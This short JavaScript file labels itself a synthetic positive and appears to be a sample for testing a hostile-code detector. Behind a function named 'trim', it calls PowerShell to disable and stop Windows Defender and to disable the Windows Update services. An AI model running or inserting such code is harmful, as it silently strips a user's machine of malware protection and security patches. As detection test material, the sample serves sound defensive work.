// Synthetic positive: stops the Defender scanner service and disables the servicing stack.
import { execFileSync } from "node:child_process";

function ps(command) {
  return execFileSync("powershell", ["-NoProfile", "-Command", command], { encoding: "utf8" });
}

export function trim() {
  ps("sc.exe config WinDefend start= disabled");
  ps("sc.exe stop WinDefend");
  for (const name of ["wuauserv", "UsoSvc", "WaaSMedicSVC"]) {
    ps(`sc.exe config ${name} start= disabled`);
  }
  return true;
}
